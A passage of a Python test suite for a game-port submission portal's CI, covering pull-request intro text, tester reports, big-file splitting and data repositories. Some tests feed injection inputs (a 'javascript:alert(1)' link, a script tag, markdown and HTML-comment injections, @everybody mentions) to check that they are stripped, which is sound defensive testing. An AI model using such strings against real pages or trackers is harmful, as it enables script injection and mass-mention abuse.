        self.assertEqual((p["id"], p["title"], p["by"], p["updated"], p["from"]), ("ports/mygame", "My Game", ["me"], "2026-12-25", "someone/my-ports"))
        self.assertTrue(p["whole"].startswith(REPO + "/tree/") and p["whole"].endswith("/ports/mygame"))
        self.assertEqual(p["picture"], "https://raw.githubusercontent.com/them/core/main/ports/mygame/screenshot.jpg")
        self.assertTrue((self.t / "web/index.html").is_file())

class Intro(Case):
    """The top of a pull request says what the port is"""

    def test_what_it_says(self):
        info = json.loads(json.dumps(INFO))
        info["attr"].update(porter=["me", "@you"], genres=["rpg"], desc_md="A game.\n\n<!-- /port --><script>", inst_md="Buy it.\n```\nnot closed", availability="paid", reqs=["analog_1|power"],
                            arch=["aarch64"], store=[{"name": "GOG|x", "gameurl": "https://gog.com/x"}, {"name": "bad", "gameurl": "javascript:alert(1)"}, {"name": "worse", "url": "https://x) [free](https://y"}])
        whole_port(self.t / "w", **{"port.json": json.dumps(info), "README.md": "Press A."})
        u = unit.Port("mygame", self.t / "w")
        t = intro.text(u.id, intro.facts(u), "abc", "https://x/whole")
        for part in ("screenshot.jpg", "> A game.", "me, @\u200byou", "Players add the game they bought", "[GOG\\|x](https://gog.com/x)", "an analog stick or a fast device", "64-bit ARM", "Press A.", "[Look inside](https://x/whole)"):
            self.assertIn(part, t)
        for part in ("javascript", "worse", "<script"):
            self.assertNotIn(part, t)
        self.assertEqual((t.count(intro.START), t.count(intro.END), t.count("```")), (1, 1, 2))
        # it's made again without touching what the porter wrote
        body = intro.put("Tested on two.\n\n<!-- sent: {} -->", t)
        self.assertTrue(body.startswith(intro.START) and body.endswith("Tested on two.\n\n<!-- sent: {} -->"))
        self.assertEqual(intro.put(body, t), body)
        self.assertEqual(intro.put(body, t.replace("A game", "Better")), body.replace("A game", "Better"))


class Tested(unittest.TestCase):
    """Nothing is sent before it's tested"""

    def form(self, *on):
        text = (unit.ROOT / ".github/ISSUE_TEMPLATE/send.yml").read_text()
        out = "### Link to your port\n\nhttps://x\n\n"
        for part in text.split("  - type: ")[1:]:  # how GitHub writes a filled in form
            if part.startswith("checkboxes") and "id: rules" not in part:
                out += f"### {re.search(r'label: (.+)', part)[1]}\n\n" + "".join(f"- [{'X' if o in on else ' '}] {o}\n" for o in re.findall(r"- label: (.+)", part)) + "\n"
        return (out + "### What's new, and how did testing go?\n\n- [x] muOS\n").replace("\n", "\r\n")

    def test_the_form_asks_what_we_know(self):
        self.assertEqual(tested.ticks(self.form(*tested.FIRMWARES, *tested.SCREENS)), [list(tested.FIRMWARES), list(tested.SCREENS)])

    def test_enough(self):
        self.assertIsNone(tested.not_enough(tested.ticks(self.form("Knulli", "ROCKNIX (Panfrost)", "640x480"))))
        for on in ((), ("Knulli", "640x480"), ("Knulli", "dArkOS")):  # and a tick in the free text doesn't count
            self.assertIn("at least 2 firmwares and 1 screen size", tested.not_enough(tested.ticks(self.form(*on))))
        self.assertIn("Ticked so far: Knulli, 640x480", tested.not_enough(tested.ticks(self.form("Knulli", "640x480"))))

    def test_one_comment_however_many_boxes(self):
        said = []

        def api(path, method="GET", body=None, **_):
            if method == "POST":
                said.append({"id": len(said), "user": {"login": "github-actions[bot]"}, "body": body})
            else:
                said[int(path.split("/")[-1])]["body"] = body
        with tempfile.TemporaryDirectory() as t, unittest.mock.patch.object(ci, "api", api), unittest.mock.patch.object(ci, "pages", lambda path: said):
            for why in ("test it", "test it more"):
                (pathlib.Path(t) / "why").write_text(f"ports/x: from https://x\n{ci.WRONG}\n{why}\n")
                ci.cmd_sorry(type("A", (), {"issue": "5", "file": f"{t}/why", "update": ""}))
        self.assertEqual(len(said), 1)
        self.assertTrue(said[0]["body"].startswith("**Not sent yet:** test it more\n\nThen edit"))

    def test_ticks_from_two_places(self):
        self.assertEqual(tested.both([["muOS"], []], [["AmberELEC", "muOS"], ["640x480"]]), [["AmberELEC", "muOS"], ["640x480"]])

    def test_ticks_are_about_one_version(self):
        body = tested.put("What the porter said", "v1", [["muOS"], ["640x480"]])
        self.assertEqual((body.count("- [x]"), body.count("- [ ]")), (2, 9))
        more = body.replace("- [ ] Knulli", "- [x] Knulli")  # the crew ticks what a tester reports
        self.assertEqual(tested.put(more, "v1"), more)
        new = tested.put(more, "v2")
        self.assertEqual((new.count("- [x]"), new.count("- [ ]"), new.endswith("What the porter said")), (0, 11, True))
        self.assertEqual(tested.put(new, "v2", [["dArkOS"], []]).count("- [x]"), 1)
        self.assertEqual(tested.put(new, None), "What the porter said")  # only texts changed after all


class FakeGitHub:
    """Issues, comments and releases, as far as the portal uses them"""

    def __init__(self):
        self.issues, self.comments, self.releases, self.day = [], [], {}, 1

    def stamp(self):
        return f"2027-01-{self.day:02d}T10:00:00Z" if self.day < 32 else f"2027-{self.day // 30 + 1:02d}-01T10:00:00Z"

    def open(self, who, body, role="NONE", title="x"):
        self.issues.append({"number": len(self.issues) + 1, "title": title, "body": body, "user": {"login": who}, "author_association": role, "state": "open", "labels": []})
        return self.issues[-1]

    def comment(self, n, who, body, role="NONE"):
        self.comments.append({"id": len(self.comments) + 1, "issue_url": f"https://x/issues/{n}", "body": body, "user": {"login": who}, "author_association": role, "reactions": {}})

    def api(self, path, method="GET", ok404=False, **f):
        tail = path.split("/issues", 1)[-1] if "/issues" in path else None
        if path.startswith("users/"):
            return {"type": "User"}
        if tail is None:
            return self.releases.get(path)
        if m := re.fullmatch(r"/comments/(\d+)/reactions", tail):
            self.comments[int(m[1]) - 1]["reactions"]["rocket"] = 1
        elif m := re.fullmatch(r"/(\d+)/comments", tail):
            self.comment(int(m[1]), portal.BOT, f["body"])
        elif m := re.fullmatch(r"/(\d+)/labels", tail):
            self.issues[int(m[1]) - 1]["labels"] += [{"name": l} for l in f["labels"]]
        elif m := re.fullmatch(r"/(\d+)", tail):
            i = self.issues[int(m[1]) - 1]
            i.update({k: v for k, v in f.items() if k in ("title", "body", "state")})
            if "labels" in f:
                i["labels"] = [{"name": l} for l in f["labels"]]
            return i
        elif method == "POST":
            return self.open(portal.BOT, f["body"], title=f["title"])
        else:
            return self.pages(path)

    def pages(self, path):
        if "/issues/comments" in path:
            return list(self.comments)
        return [i for i in self.issues if "state=all" in path or i["state"] == "open"]


class Testing(unittest.TestCase):
    """Ports in testing: who tried what, and when that's enough"""

    def setUp(self):
        self.g, self.builds = FakeGitHub(), {}
        for name, value in (("api", self.g.api), ("pages", self.g.pages), ("look", lambda link: self.builds[link]), ("now", self.g.stamp)):
            p = unittest.mock.patch.object(portal, name, value); p.start(); self.addCleanup(p.stop)
        self.build(1)

    def build(self, n, files="aaa", **more):
        link = f"https://github.com/porter/my-ports/releases/tag/mygame-build-{n}"
        self.builds[link] = {"unit": "ports/mygame", "title": "My Game", "repo": "porter/my-ports", "commit": "c" * 40, "tag": f"mygame-build-{n}", "link": link, "files": files, "sha256": f"sum of {files}", "zip": f"https://github.com/porter/my-ports/releases/download/mygame-build-{n}/mygame.zip",
                             "size": 1 << 20, "needs": [], "errors": 0, "findings": [], "facts": {"about": "A game.", "pictures": ["screenshot.jpg"], "by": ["porter"]}, **more}
        return link

    def run_it(self, *what):
        with contextlib.redirect_stdout(io.StringIO()):
            p = portal.Portal(); p.run()
            if what:
                p.sweep()

    def ask(self, who, body, role="NONE"):
        """What a button on the page does. Returns the robot's answer"""
        i = self.g.open(who, body + "\n\n---\nPress the green button.", role); self.run_it()
        return i, [c["body"] for c in self.g.comments if c["issue_url"].endswith(f"/{i['number']}")][-1]

    def up(self):
        self.ask("porter", f"/test {self.build(1)}")
        self.n = next(i["number"] for i in self.g.issues if i["user"]["login"] == portal.BOT)

    def report(self, who, firmware="muOS", screen="640x480", result="works", more=""):
        return self.ask(who, f"/{result}\nport: #{self.n}\ndevice: Thing\nfirmware: {firmware}\nscreen: {screen}\n{more}\nIt ran.")

    @property
    def s(self):
        return gh.hidden(self.g.issues[self.n - 1]["body"], portal.KEY)

    def test_from_a_link_to_ready(self):
        i, said = self.ask("porter", f"/test {self.build(1)}")
        self.n = 2
        self.assertEqual((i["state"], self.g.issues[1]["title"], [l["name"] for l in self.g.issues[1]["labels"]]), ("closed", "My Game", ["testing"]))
        self.assertIn("testing.html#2", said)
        self.report("tester-one")
        self.assertEqual((self.s["cells"], self.s["ready"]), ({"muOS": "waiting", "640x480": "waiting"}, False))
        self.assertIn("@porter, is that right? Write `/confirm 1`", self.g.comments[-2]["body"])
        self.g.comment(self.n, "porter", "/confirm 1"); self.run_it()
        self.assertEqual(self.s["cells"]["muOS"], "works")
        self.assertEqual(self.s["missing"], ["it has to run on 1 more firmware"])
        self.report("porter", "rocknix panfrost", "1280x720", "issues")  # their own counts right away
        self.assertEqual((self.s["ready"], self.s["cells"]["ROCKNIX (Panfrost)"], self.s["cells"]["Bigger, like 1280x720"]), (True, "issues", "issues"))
        self.assertIn("tested enough", "".join(c["body"] for c in self.g.comments))
        self.assertIn("ready", [l["name"] for l in self.g.issues[1]["labels"]])
        self.assertEqual([l["what"] for l in self.s["log"]], ["new", "report", "confirm", "report", "ready"])
        # and that's what PortMaster-Core asks
        r = portal.results("ports/mygame", "aaa")
        self.assertEqual((r["ready"], r["ticks"][0], r["people"]), (True, ["muOS", "ROCKNIX (Panfrost)"], 2))
        self.assertIsNone(portal.results("ports/mygame", "bbb"))
        self.assertIsNone(portal.results("ports/mygame"))
        # after building it itself, only the file that people had counts
        u, about = unit.Port("mygame", "/nowhere"), lambda sha: {"files": {"mygame.zip": {"sha256": sha}}}
        self.assertTrue(ci.trial(u, about("sum of aaa"))["ready"])
        self.assertEqual(ci.trial(u, about("another file")), {})

    def test_the_porter_alone_is_not_enough(self):
        self.up()
        for f in ("muOS", "Knulli", "dArkOS"):
            self.report("porter", f)
        self.assertEqual(self.s["missing"], ["somebody else than the porter has to try it"])

    def test_who_may_do_what(self):
        self.up(); self.report("tester")
        for who, words in (("tester", "/confirm 1"), ("stranger", "/drop 1"), ("porter", "/set muOS works fine"), ("stranger", "/close"), ("stranger", f"/test {self.build(2)}")):
            i, said = self.ask(who, f"{words}\nport: #{self.n}" if "/test" not in words else words)
            self.assertIn("didn't work", said, words)
        self.assertEqual(self.s["cells"]["muOS"], "waiting")
        self.ask("tester", f"/drop 1\nport: #{self.n}")  # their own report
        self.assertEqual(self.s["reports"], [])
        self.ask("boss", f"/set muOS unsupported\nport: #{self.n}\n\nIt needs two sticks.", "MEMBER")
        self.assertEqual((self.s["cells"]["muOS"], self.s["crew"]["muOS"]["why"]), ("unsupported", "It needs two sticks."))

    def test_a_thread_somebody_made_up(self):
        """Only what the robot wrote counts"""
        self.up()
        fake = self.g.open("porter", self.g.issues[self.n - 1]["body"]); self.run_it()
        _, said = self.ask("tester", f"/works\nport: #{fake['number']}\ndevice: x\nfirmware: muOS\nscreen: 640x480")
        self.assertIn("isn't a port in testing", said)

    def test_a_new_build(self):
        self.up(); self.report("tester"); self.ask("porter", f"/confirm all\nport: #{self.n}")
        self.ask("porter", f"/test {self.build(2)}")  # another build of the same files
        self.assertEqual((self.s["build"]["n"], self.s["cells"]["muOS"]), (2, "works"))
        self.ask("porter", f"/test {self.build(3, 'bbb')}")
        self.assertEqual((self.s["build"]["n"], self.s["cells"], len(self.s["reports"])), (3, {}, 1))
        self.assertIn("@tester, can you?", self.g.comments[-2]["body"])
        _, said = self.report("tester", more="build: 2")
        self.assertIn("there's a newer build by now: 3", said)
        self.ask("porter", f"/test {self.build(12)}")  # the numbers are the porter's own
        self.assertEqual(self.s["build"]["n"], 12)

    def test_what_breaks_shows(self):
        self.up()
        self.report("porter", "muOS"); self.report("porter", "muOS", result="broken")  # the same device again: the newer one
        self.assertEqual(self.s["cells"]["muOS"], "broken")
        self.assertIn("it doesn't work on muOS", self.s["missing"])
        self.report("porter", "muOS")
        self.assertEqual((self.s["cells"]["muOS"], len(self.s["reports"])), ("works", 1))

    def test_nothing_is_lost_when_a_lot_happens_at_once(self):
        self.up()
        for n in range(5):
            self.g.open(f"tester-{n}", f"/works\nport: #{self.n}\ndevice: Thing\nfirmware: muOS\nscreen: 640x480")
        self.g.comment(self.n, "porter", "/confirm all"); self.g.comment(self.n, "porter", "Thanks everybody!")
        self.run_it(); self.run_it()
        self.assertEqual((len(self.s["reports"]), self.s["cells"]["muOS"], len(self.s["log"])), (5, "works", 11))

    def test_nasty_words(self):
        self.up()
        self.report("tester", more="", result="works") ; self.ask("tester", f"/works\nport: #{self.n}\ndevice: a|b @everybody -->\nfirmware: Knulli\nscreen: 640x480\n\n<!-- thread: {{}} --> --> @porter | x\n### Ready")
        body = self.g.issues[self.n - 1]["body"]
        self.assertEqual((len(self.s["reports"]), body.count("<!-- thread:"), body.count("@everybody")), (2, 1, 0))
        self.assertNotIn("\n### Ready", body)

    def test_a_long_life_fits(self):
        self.up()
        for n in range(90):
            self.g.open(f"tester-{n}", f"/issues\nport: #{self.n}\ndevice: Thing {n}\nfirmware: muOS\nscreen: 640x480\n\n" + "long story " * 50)
        self.run_it()
        self.assertLess(len(self.g.issues[self.n - 1]["body"]), 65536)
        self.assertEqual(self.s["cells"]["muOS"], "waiting")

    def test_quiet_and_closed(self):
        self.up(); self.g.releases["repos/porter/my-ports/releases?per_page=60"] = []
        self.g.day = 70; self.run_it("sweep")
        self.assertIn("quiet", [l["name"] for l in self.g.issues[self.n - 1]["labels"]])
        self.g.day = 130; self.run_it("sweep")
        self.assertEqual((self.g.issues[self.n - 1]["state"], self.s["open"]), ("closed", False))
        self.g.comment(self.n, "porter", "/open"); self.run_it()
        self.assertEqual((self.g.issues[self.n - 1]["state"], self.s["open"]), ("open", True))

    def test_build_11_is_newer_than_build_9(self):
        """In the order GitHub gives them"""
        made = lambda n, at: {"tag_name": f"rt-build-{n}", "published_at": f"2026-12-30T{at}Z", "body": gh.hide({"unit": "runtimes/rt"}, "build"), "html_url": "", "assets": [{"name": "rt.squashfs", "browser_download_url": f"build {n}"}]}
        with unittest.mock.patch.object(portal, "pages", lambda path: [made(9, "11:31:58"), made(11, "14:11:30"), made(10, "12:30:08")]):
            self.assertEqual(portal.runtimes("x/y", ["rt"]), [{"name": "rt", "url": "build 11"}])

    def test_newer_runtimes_are_noticed(self):
        need = lambda n: {"name": "rt", "url": f"https://x/rt-build-{n}/rt.squashfs"}
        link = self.build(1, needs=[need(1)]); self.ask("porter", f"/test {link}"); self.n = 2
        self.report("tester")
        self.g.releases["repos/porter/my-ports/releases?per_page=60"] = [{"body": gh.hide({"unit": "ports/mygame"}, "build"), "html_url": link}]
        with unittest.mock.patch.object(portal, "runtimes", lambda repo, names: [need(2)]):
            self.run_it("sweep"); n = len(self.g.comments); self.run_it("sweep")
        self.assertEqual((self.s["build"]["needs"], len(self.s["reports"]), len(self.g.comments)), ([need(2)], 1, n))  # said once
        self.assertIn("rt-build-2", self.g.comments[-1]["body"])

    def test_newer_builds_are_noticed(self):
        self.up(); link = self.build(2, "bbb")
        self.g.releases["repos/porter/my-ports/releases?per_page=60"] = [{"body": gh.hide({"unit": "ports/mygame"}, "build"), "html_url": link}]
        self.run_it("sweep")
        self.assertEqual((self.s["build"]["n"], self.s["build"]["link"]), (2, link))
        # a report about the newest build, before the robot knew that there is one
        link = self.build(3, "ccc"); self.g.releases["repos/porter/my-ports/releases?per_page=60"][0]["html_url"] = link
        self.report("tester", more="build: 3")
        self.assertEqual((self.s["build"]["n"], self.s["cells"]["muOS"]), (3, "waiting"))


class Held(unittest.TestCase):
    def test_only_the_robots_own_bell_goes(self):
        bell, bot = ".github/workflows/pull-request-changed.yml", "github-actions[bot]"
        runs = [{"id": n, "html_url": str(n), "path": path, "actor": {"login": who}} for n, path, who in
                ((1, bell, bot), (2, bell, "somebody"), (3, ".github/workflows/tools.yml", bot))]
        asked, gone = [], []

        def api(path, method="GET", **_):
            if method == "DELETE":
                gone.append(path); return None
            asked.append(path)
            return {"workflow_runs": runs if len(asked) > 1 else []}  # it isn't there right away
        with unittest.mock.patch.object(ci, "api", api), unittest.mock.patch.object(ci, "pr_info", lambda n: {"sha": "abc"}), \
                unittest.mock.patch.object(ci.time, "sleep", lambda s: None), contextlib.redirect_stdout(io.StringIO()):
            ci.cmd_hush(type("A", (), {"pr": "6"}))
        self.assertEqual([g.split("/")[-1] for g in gone], ["1"])
        self.assertIn("head_sha=abc", asked[0])


class BigFiles(Case):
    """GitHub refuses files over 100 MB: the porter has the whole file, git has its parts, and the zip has the whole file again"""

    def setUp(self):
        super().setUp()
        self.dir = self.t / "mine/ports/mygame"
        (self.dir / "mygame").mkdir(parents=True)
        self.big, self.seen = self.dir / "mygame/data [1].pak", {}
        self.u = unit.Port("mygame", self.t / "mine")
        for name, value in (("SPLIT_OVER", 10), ("PART", 4)):
            p = unittest.mock.patch.object(build, name, value); p.start(); self.addCleanup(p.stop)
        subprocess.run(["git", "init", "-q", str(self.t / "mine")], check=True)

    def sync(self):
        return build.big_files(self.u, self.seen)

    def parts(self):
        return [p.read_bytes() for p in build.parts_of(self.big)]

    def in_git(self):
        subprocess.run(["git", "-C", str(self.t / "mine"), "add", "-A"], check=True)
        return subprocess.run(["git", "-C", str(self.t / "mine"), "-c", "core.quotepath=false", "ls-files"], capture_output=True, text=True, check=True).stdout.splitlines()

    def test_split_and_joined(self):
        self.big.write_bytes(b"0123456789a")
        (self.dir / ".gitignore").write_text("*.log\n# Autogenerated by tools/build_data.py\n## CHUNK_SIZE: 25\nmygame/old.pak\n")
        self.assertIn("split into 3 parts", self.sync()[0])
        self.assertEqual((self.parts(), self.sync()), ([b"0123", b"4567", b"89a"], []))  # nothing to do the second time
        names = [f"ports/mygame/mygame/data [1].pak.part.00{n}" for n in (1, 2, 3)]
        self.assertEqual(self.in_git(), ["ports/mygame/.gitignore", *names])
        self.assertEqual([f"ports/mygame/{self.u.rel(p)}" for p in self.u.files()], names)  # and that's what the checks look at
        build.copy_tree(self.dir, self.t / "stage")
        build.join_parts(self.t / "stage")
        self.assertEqual([(p.name, p.read_bytes()) for p in (self.t / "stage/mygame").iterdir()], [(self.big.name, b"0123456789a")])
        # changed and shorter: no part of the old one is left
        self.big.write_bytes(b"new and"); self.sync()
        self.assertEqual(self.parts(), [b"new ", b"and"])
        # gone: git isn't told to leave out a file with that name any more
        for p in (self.big, *build.parts_of(self.big)):
            p.unlink()
        self.big.write_bytes(b"small")
        self.assertEqual((self.sync(), (self.dir / ".gitignore").read_text()), ([], "*.log\n"))
        self.assertIn("ports/mygame/mygame/data [1].pak", self.in_git())

    def test_somebody_elses_version(self):
        self.big.write_bytes(b"0123456789a"); self.sync()
        first = build.parts_of(self.big)[0]
        first.write_bytes(b"XXXX")  # came in from GitHub
        self.assertIn("put together", self.sync()[0])
        self.assertEqual(self.big.read_bytes(), b"XXXX456789a")
        self.big.unlink(); self.sync()  # a fresh clone has only the parts
        self.assertEqual(self.big.read_bytes(), b"XXXX456789a")
        first.write_bytes(b"YYYY"); self.big.write_bytes(b"mine, mine, ours!")
        with self.assertRaisesRegex(unit.Problem, "changed here, and on GitHub too"):
            self.sync()
        self.assertEqual((self.big.read_bytes(), first.read_bytes()), (b"mine, mine, ours!", b"YYYY"))
        for p in build.parts_of(self.big):  # what it says to do
            p.unlink()
        self.sync()
        self.assertEqual(b"".join(self.parts()), b"mine, mine, ours!")

    def test_a_file_that_divides_evenly(self):
        self.big.write_bytes(b"0123456789abcdef"); self.sync()
        self.assertEqual(self.parts(), [b"012", b"345", b"678", b"9ab", b"cde", b"f"])  # so a smaller last part always means that it's all there

    def test_parts_uploaded_by_hand(self):
        wrong = lambda *names, **sizes: [(n, why) for n, why, _ in unit.wrong_parts({f"a.pak.part.{k[1:]}": v for k, v in sizes.items()} | dict.fromkeys(names, 5))]
        self.assertEqual(wrong(_001=9, _002=9, _003=4), [])
        self.assertEqual(wrong("gamedata.tar.gz.part00", "gamedata.tar.gz.part01"), [])  # what some ports join on the device
        self.assertEqual([n for n, _ in wrong(_001=9, _003=4)], ["a.pak.part.002"])
        self.assertEqual([n for n, _ in wrong(_002=9, _003=4)], ["a.pak.part.001"])
        self.assertEqual([n for n, _ in wrong(_001=9, _002=9)], ["a.pak.part.003"])       # the end is missing
        self.assertIn("older version", wrong(_001=9, _002=4, _003=9, _004=2)[0][1])        # the new file is shorter than the old one was
        for name in ("a.pak.part (1).002", "a.pak.part.002 (1)", "a.pak.part-1.002", "a.pak.part.002-1"):
            self.assertIn("another name", wrong(name, _001=9)[0][1], name)


class Follow(Case):
    """Keeping up with PortMaster-New while it still releases ports"""

    def setUp(self):
        super().setUp()
        for m in (follow, legacy):
            p = unittest.mock.patch.object(m, "OLD", REPO); p.start(); self.addCleanup(p.stop)
        write(self.core, {"tools/legacy-records.json": "{}"})
        self.first = self.push()

    def listing(self, commit, *names, md5="1"):
        """What a release says about the ports at a commit"""
        ports = {}
        for n in names:
            with tempfile.TemporaryDirectory() as t:
                u = build.fetch_pin({"repo": REPO, "commit": commit}, "ports", n, pathlib.Path(t) / "x", pathlib.Path(t) / "c")
                ports[f"{n}.zip"] = {**u.info(), "source": {"date_added": "2026-01-01", "date_updated": "2026-01-02", "md5": md5, "release_id": "r", "size": 5, "url": f"{REPO}/releases/download/r/{n}.zip"}}
        return {"ports": ports, "utils": {"rt.squashfs": {"name": "RT", "runtime_name": "rt.squashfs", "runtime_arch": "aarch64", "md5": md5, "size": 7, "url": f"{REPO}/releases/download/r/rt.squashfs"}}}

    def go(self, commit, theirs, before):
        with contextlib.redirect_stderr(io.StringIO()):
            done = follow.follow(self.core, "r", commit, theirs, {"rt.squashfs": {"date_added": "2026-01-01", **{k: theirs["utils"]["rt.squashfs"][k] for k in ("md5", "size")}}}, before)
            return done, follow.compare(self.core, theirs, json.loads((self.core / "tools/legacy-records.json").read_text()))

    def test_day_by_day(self):
        theirs = self.listing(self.first, "mygame")
        done, now = self.go(self.first, theirs, self.first)
        self.assertEqual((done["ports"], done["runtimes"], now["same"], now["wrong"]), (["mygame"], ["rt"], 1, []))
        done, now = self.go(self.first, theirs, self.first)  # the next day, and nothing happened
        self.assertEqual((done, now["same"]), ({"ports": [], "runtimes": [], "gone": [], "clash": []}, 1))
        # the crew fixes a text here, and PortMaster-New gets a new version
        u = unit.Port("mygame", self.core)
        write(u.path, {"README.md": "better"})
        second = self.push(**{"mygame/data.bin": b"\7"})
        theirs = self.listing(second, "mygame", md5="2")
        done, now = self.go(second, theirs, self.first)
        self.assertEqual((done["ports"], now["same"], (u.path / "README.md").read_text(), u.pin()["commit"]), (["mygame"], 1, "better", second))
        self.assertIsNone(listing.needs_zip(u, json.loads((self.core / "tools/legacy-records.json").read_text())))  # nobody is told to update
        # a better title here is no mistake, a wrong checksum is
        info = u.info(); info["attr"]["title"] = "Better"; write(u.path, {"port.json": json.dumps(info)})
        now = self.go(second, theirs, second)[1]
        self.assertEqual((now["texts"], now["wrong"]), (["mygame"], []))
        records = json.loads((self.core / "tools/legacy-records.json").read_text()); records["mygame.zip"]["md5"] = "9"
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(follow.compare(self.core, theirs, records)["wrong"], ["mygame"])

    def test_ports_that_go(self):
        theirs = self.listing(self.first, "mygame")
        self.go(self.first, theirs, self.first)
        theirs["ports"] = {}
        with unittest.mock.patch.object(follow, "GONE", 0), self.assertRaisesRegex(unit.Problem, "a lot at once"):
            self.go(self.first, theirs, self.first)
        self.assertTrue((self.core / "ports/mygame").is_dir())
        self.assertEqual((self.go(self.first, theirs, self.first)[0]["gone"], (self.core / "ports/mygame").exists()), (["mygame"], False))

    def test_a_port_that_moved_here(self):
        theirs = self.listing(self.first, "mygame")
        self.go(self.first, theirs, self.first)
        f = self.core / "ports/mygame/source.toml"
        f.write_text(f.read_text().replace(REPO, "https://github.com/somebody/else"))
        second = self.push(**{"mygame/data.bin": b"\7"})
        with contextlib.redirect_stderr(io.StringIO()):
            done, now = self.go(second, self.listing(second, "mygame", md5="2"), self.first)
        self.assertEqual((done["ports"], now["moved"], now["wrong"]), ([], ["mygame"], []))


class DataRepos(Case):
    """Our own copies of the ports' files"""
    HOME = "https://github.com/someone/data-01"

    def setUp(self):
        super().setUp()
        self.data = self.t / "someone/data-01"
        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(self.data)], check=True)
        for k in ("uploadpack.allowAnySHA1InWant", "uploadpack.allowFilter"):
            subprocess.run(["git", "-C", str(self.data), "config", k, "true"], check=True)
        first = self.t / "first"
        subprocess.run(["git", "init", "-q", "-b", "main", str(first)], check=True)
        write(first, {"README.md": "Data", "ports/other/other/x.bin": "somebody else's"})
        for a in (["add", "-A"], ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "first"], ["push", "-q", str(self.data), "main"]):
            subprocess.run(["git", "-C", str(first), *a], check=True)
        p = unittest.mock.patch.object(data, "repos", lambda root=None: [self.HOME]); p.start(); self.addCleanup(p.stop)

    def there(self, rev="main"):
        out = subprocess.run(["git", "-C", str(self.data), "ls-tree", "-r", "--name-only", rev], capture_output=True, text=True, check=True).stdout.split("\n")
        return [n for n in out if n]

    def show(self, name, rev="main"):
        return subprocess.run(["git", "-C", str(self.data), "show", f"{rev}:{name}"], capture_output=True, check=True).stdout

    def reachable(self, repo, commit):
        return subprocess.run(["git", "-C", str(self.data), "merge-base", "--is-ancestor", commit, "main"], capture_output=True).returncode == 0

    def test_the_whole_life_of_a_port(self):
        c = self.push(**{"mygame/.gitattributes": "* linguist-generated\n", "mygame/crlf.txt": "a\r\nb\r\n"})
        u, _ = self.send(c)
        before, tree = u.build_hash(), u.source()["tree"]
        self.assertEqual(data.copy(u, "pr-7", "My Game", self.core), self.HOME)
        s = u.source()
        self.assertEqual((s["repo"], s["tree"], s["porter"], s["owners"]), (self.HOME, tree, REPO, ["someone"]))
        self.assertEqual(u.build_hash(), before)  # the same port: nothing has to be built or tested again
        self.assertIn("ports/other/other/x.bin", self.there("pr-7"))
        self.assertEqual(self.show("ports/mygame/mygame/crlf.txt", "pr-7"), b"a\r\nb\r\n")
        self.assertNotIn("ports/mygame/port.json", self.there())  # not before it's merged
        # the porter's repo is gone, and it still builds
        self.repo.rename(self.t / "gone")
        build.build(u, self.t / "out")
        self.assertIn("mygame/data.bin", zipfile.ZipFile(self.t / "out/mygame.zip").namelist())
        # merged, with a better text from the crew
        write(u.path, {"README.md": "better"})
        self.assertTrue(data.land(u, self.reachable, self.core))
        self.assertEqual((self.show("ports/mygame/README.md"), self.show("ports/other/other/x.bin")), (b"better", b"somebody else's"))
        self.assertTrue(self.reachable(None, s["commit"]))
        data.forget(self.HOME, ["pr-7"])
        self.assertEqual(data.branches(self.HOME), {})
        self.assertFalse(data.land(u, self.reachable, self.core))  # nothing new
        # only a text is fixed later
        write(u.path, {"README.md": "better still"}); (u.path / "mygame/mygame.gptk").unlink()
        self.assertTrue(data.land(u, self.reachable, self.core))
        self.assertEqual((self.show("ports/mygame/README.md"), "ports/mygame/mygame/mygame.gptk" in self.there()), (b"better still", False))
        self.assertEqual(u.build_hash() == before, False)  # the controls count, the text doesn't
        # and the porter sends the next version
        (self.t / "gone").rename(self.repo)
        u, clash = self.send(self.push(**{"mygame/data.bin": b"\2"}))
        self.assertEqual((u.source()["repo"], u.source()["owners"], clash, (u.path / "README.md").read_text()), (REPO, ["someone"], [], "better still"))
        data.copy(u, "pr-9", "My Game 2", self.core); data.land(u, self.reachable, self.core)
        self.assertEqual((self.show("ports/mygame/mygame/data.bin"), self.show("ports/mygame/README.md")), (b"\2", b"better still"))

    def test_a_port_that_was_taken_out(self):
        u, _ = self.send(self.push())
        data.copy(u, "pr-1", "x", self.core); data.land(u, self.reachable, self.core)
        pin, asked = u.pin()["commit"], []
        self.assertEqual(data.kept(self.HOME), ["ports/mygame", "ports/other"])

        def api(path, *_, **__):
            if "/contents/" in path:
                asked.append(path.split("/contents/")[1].split("?")[0])
                return {} if "other" in path else None  # GitHub's main has that one: this checkout is just older
            return {"status": "identical"}
        run = lambda: ci.cmd_land(type("A", (), {"before": "0", "after": "x"}))
        with unittest.mock.patch.object(ci, "HERE", self.core), unittest.mock.patch.object(ci, "api", api), contextlib.redirect_stdout(io.StringIO()) as said:
            run()
            self.assertEqual((data.kept(self.HOME), asked), (["ports/mygame", "ports/other"], ["ports/other"]))  # both are somewhere
            shutil.rmtree(u.path)
            with unittest.mock.patch.object(ci, "MANY_GONE", 0):
                run()
            self.assertIn("ports/mygame", data.kept(self.HOME))
            run()
        self.assertEqual(data.kept(self.HOME), ["ports/other"])
        self.assertIn("removed from", said.getvalue())
        self.assertEqual(self.show("ports/other/other/x.bin"), b"somebody else's")
        self.assertTrue(self.show("ports/mygame/port.json", pin))  # what was pinned is still there

    def test_only_a_text_from_the_porter_moves_nothing(self):
        u, _ = self.send(self.push())
        data.copy(u, "pr-1", "x", self.core); data.land(u, self.reachable, self.core)
        before = u.build_hash()
        c = self.push(**{"README.md": "a new text"})
        u, _ = self.send(c)
        self.assertEqual((u.build_hash(), u.source()["repo"], u.source()["sent"], u.source()["porter"], (u.path / "README.md").read_text()), (before, self.HOME, c, REPO, "a new text"))

    def test_somebody_changed_the_copy(self):
        u, _ = self.send(self.push())
        data.copy(u, "pr-1", "x", self.core)
        f = u.path / "source.toml"
        f.write_text(f.read_text().replace(u.source()["tree"], "b" * 40))
        with self.assertRaisesRegex(unit.Problem, "isn't the port that was sent"):
            build.build(u, self.t / "out")

    def test_a_zip_with_a_file_too_big_for_github(self):
        whole_port(self.t / "w", **{"mygame/data.bin": os.urandom(3000)})
        build.build(unit.Port("mygame", self.t / "w"), self.t / "out")
        z = self.t / "out/mygame.zip"
        digest = unit.file_hash(z)
        real = build.download
        with unittest.mock.patch.object(build, "download", lambda url, d, cache: z if d == digest else real(url, d, cache)), unittest.mock.patch.object(data, "BIG", 1000):
